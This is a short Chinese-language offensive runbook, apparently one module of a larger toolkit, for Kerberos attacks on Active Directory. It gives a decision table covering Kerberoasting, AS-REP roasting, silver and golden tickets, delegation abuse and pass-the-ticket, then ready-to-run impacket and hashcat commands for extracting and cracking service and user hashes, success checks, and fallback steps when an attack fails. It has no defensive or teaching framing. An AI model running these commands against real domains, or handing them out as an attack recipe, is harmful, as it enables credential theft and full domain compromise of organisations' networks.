## 决策表

| 条件 | 攻击 | 产出 |
| --- | --- | --- |
| 有 SPN 的普通账号 | Kerberoast | 服务账号 TGS，离线爆破 |
| 账号关闭预认证 | AS-REP roasting | AS-REP，离线爆破 |
| 拿到服务账号口令/哈希 | 银票据 | 伪造服务票据 |
| 拿到 `krbtgt` 哈希 | 金票据 | 任意用户 TGT |
| 非约束委派 | 打印机 bug / 强制认证 | 目标机器 TGT |
| 约束委派 | S4U2Self + S4U2Proxy | 目标服务票据 |
| 基于资源的约束委派 | 写 `msDS-AllowedToActOnBehalfOfOtherIdentity` | 目标服务票据 |
| 有域管票据 | Pass-the-Ticket | 直接访问 |

## 最小可执行串

```bash
# Kerberoast
impacket-GetUserSPNs DOMAIN/USER:PASSWORD -dc-ip DC -request -outputfile spns.txt
hashcat -m 13100 spns.txt WORDLIST

# AS-REP roasting
impacket-GetNPUsers DOMAIN/ -dc-ip DC -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt WORDLIST

# 票据查看 / 导入
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
```

## 判据

- roast `hit`：拿到可爆破的哈希且字典命中；命中后用该口令登录验证
- 票据伪造 `hit`：`klist` 显示票据 + 目标服务返回 200
- 金票据要验证 `krbtgt` 哈希版本（AES256 与 RC4 需分别构造）
- 时间：票据有效期、时钟偏移 ≤ 5 分钟

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 无 SPN 可枚举 | 找 AS-REP、委派配置、ACL 路径 |
| 爆破不中 | 换规则（hashcat `-r`）、换字典；记录已试规则 |
| 银票据被拒 | 检查服务 SPN 与账号哈希版本，PAC 校验是否开启 |
| 委派不可用 | 转 `rift-acl` 找可写 ACL 的对象 |
